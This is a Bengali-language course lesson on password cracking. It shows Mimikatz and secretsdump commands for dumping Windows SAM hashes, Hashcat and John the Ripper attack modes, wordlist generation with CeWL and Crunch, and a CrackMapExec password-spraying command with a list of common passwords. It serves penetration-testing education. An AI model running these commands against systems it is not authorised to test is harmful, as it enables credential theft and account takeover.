# ক্লাস ২৪: পাসওয়ার্ড ক্র্যাকিং 🔓

## 📌 এই ক্লাসে যা শিখবেন

- পাসওয়ার্ড স্টোরেজ ও হ্যাশিং
- অফলাইন ক্র্যাকিং (Hashcat, John the Ripper)
- অনলাইন ক্র্যাকিং (Hydra, Medusa)
- Rainbow Tables ও Wordlists
- পাসওয়ার্ড স্প্রেয়িং

---

## ১. পাসওয়ার্ড কিভাবে সংরক্ষণ হয়

### Linux (/etc/shadow)

```
user:$6$salt$hash:18000:0:99999:7:::

$6$ = SHA-512
$5$ = SHA-256
$2a$ = bcrypt
$1$ = MD5 (দুর্বল)
```

### Windows (SAM Database)

```
SAM Location: C:\Windows\System32\config\SAM

Hash Format: LM:NTLM
NTLM = MD4(UTF-16LE(password))

SAM Extract (Mimikatz):
privilege::debug
token::elevate
lsadump::sam

# Offline extraction
reg save HKLM\SAM sam.save
reg save HKLM\SYSTEM sys.save
python3 secretsdump.py -sam sam.save -system sys.save LOCAL
```

---

## ২. Hashcat — GPU-based Cracker (সবচেয়ে দ্রুত!)

```bash
# Hash Mode চিনুন
hashcat --example-hashes | grep -i ntlm

# সাধারণ Hash Modes:
# 0    = MD5
# 100  = SHA1
# 1000 = NTLM
# 1800 = SHA-512 (Linux)
# 3200 = bcrypt
# 5600 = NetNTLMv2
# 13100 = Kerberoasting
# 22000 = WPA-PBKDF2-PMKID+EAPOL

# Dictionary Attack
hashcat -m 1000 hashes.txt /usr/share/wordlists/rockyou.txt

# Rules সহ (আরো বেশি কম্বিনেশন)
hashcat -m 1000 hashes.txt wordlist.txt -r /usr/share/hashcat/rules/best64.rule

# Brute Force (Mask Attack)
hashcat -m 1000 hashes.txt -a 3 ?u?l?l?l?d?d?d?d
# ?u = uppercase, ?l = lowercase, ?d = digit
# Pattern: Abcd1234

# Combination Attack
hashcat -m 0 hashes.txt wordlist1.txt wordlist2.txt -a 1

# Show cracked
hashcat -m 1000 hashes.txt --show
```

---

## ৩. John the Ripper

```bash
# Linux shadow file crack
sudo john /etc/shadow --wordlist=/usr/share/wordlists/rockyou.txt

# হ্যাশ ফরম্যাট
john --format=raw-md5 hashes.txt --wordlist=rockyou.txt
john --format=nt hashes.txt --wordlist=rockyou.txt

# Zip password
zip2john secret.zip > zip_hash.txt
john zip_hash.txt --wordlist=rockyou.txt

# SSH key passphrase
ssh2john id_rsa > ssh_hash.txt
john ssh_hash.txt --wordlist=rockyou.txt

# Cracked passwords দেখুন
john --show hashes.txt
```

---

## ৪. Wordlists ও Custom Lists

```bash
# জনপ্রিয় Wordlists:
/usr/share/wordlists/rockyou.txt        # ১.৪ কোটি passwords
/usr/share/seclists/Passwords/          # SecLists collection

# Custom wordlist তৈরি — CeWL
cewl http://target.com -d 3 -m 5 -w custom_wordlist.txt

# Username wordlist
# /usr/share/seclists/Usernames/

# Crunch দিয়ে custom wordlist
crunch 8 8 -t @@@@%%%% -o wordlist.txt
# @=lowercase, %=numbers → abcd1234 ধরনের
```

---

## ৫. Password Spraying

```
একটি পাসওয়ার্ড অনেক অ্যাকাউন্টে try করা (lockout এড়াতে)

সাধারণ পাসওয়ার্ড:
├── Password1!
├── Company2024!
├── Summer2024
├── Welcome1!
├── P@ssw0rd
└── Season+Year+!

Tools:
├── CrackMapExec (SMB/LDAP)
├── Spray (GitHub)
├── Ruler (Exchange)
└── MSOLSpray (O365)
```

```bash
# CrackMapExec Password Spraying
crackmapexec smb 192.168.1.0/24 -u users.txt -p 'Password1!' --continue-on-success
```

---

## ✅ চেকলিস্ট

- [ ] পাসওয়ার্ড হ্যাশ ফরম্যাট চিনতে পারি
- [ ] Hashcat ব্যবহার করতে পারি
- [ ] John the Ripper ব্যবহার করতে পারি
- [ ] Custom wordlist তৈরি করতে পারি
- [ ] Password spraying কনসেপ্ট বুঝি

---

[⬅️ আগের ক্লাস](class-23.md) | [➡️ পরবর্তী ক্লাস: ক্লাস ২৫ — Linux Privilege Escalation](class-25.md)
